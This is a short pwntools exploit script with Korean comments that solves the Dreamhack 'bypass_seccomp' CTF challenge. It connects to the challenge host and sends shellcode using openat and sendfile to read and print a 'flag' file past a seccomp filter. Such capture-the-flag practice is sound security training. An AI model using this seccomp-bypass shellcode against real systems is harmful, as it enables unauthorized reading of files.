from pwn import *

context.arch = 'x86_64'

# p = process('./bypass_seccomp')
p = remote('host3.dreamhack.games', 11688)

# openat(AT_FDCWD, "flag", O_RDONLY)
# x86_64에서 AT_FDCWD는 -100이다.
shellcode = shellcraft.openat(-100, 'flag', 0)

# sendfile(1, rax, 0, 100)
# 표준출력(1)로, openat의 결과물(rax)인 fd 내용을, offset 0부터, 100바이트만큼 쏜다.
shellcode += shellcraft.sendfile(1, 'rax', 0, 100)

# 프로그램 종료
shellcode += shellcraft.exit(0)


p.sendlineafter(b"shellcode: ", asm(shellcode))
p.interactive()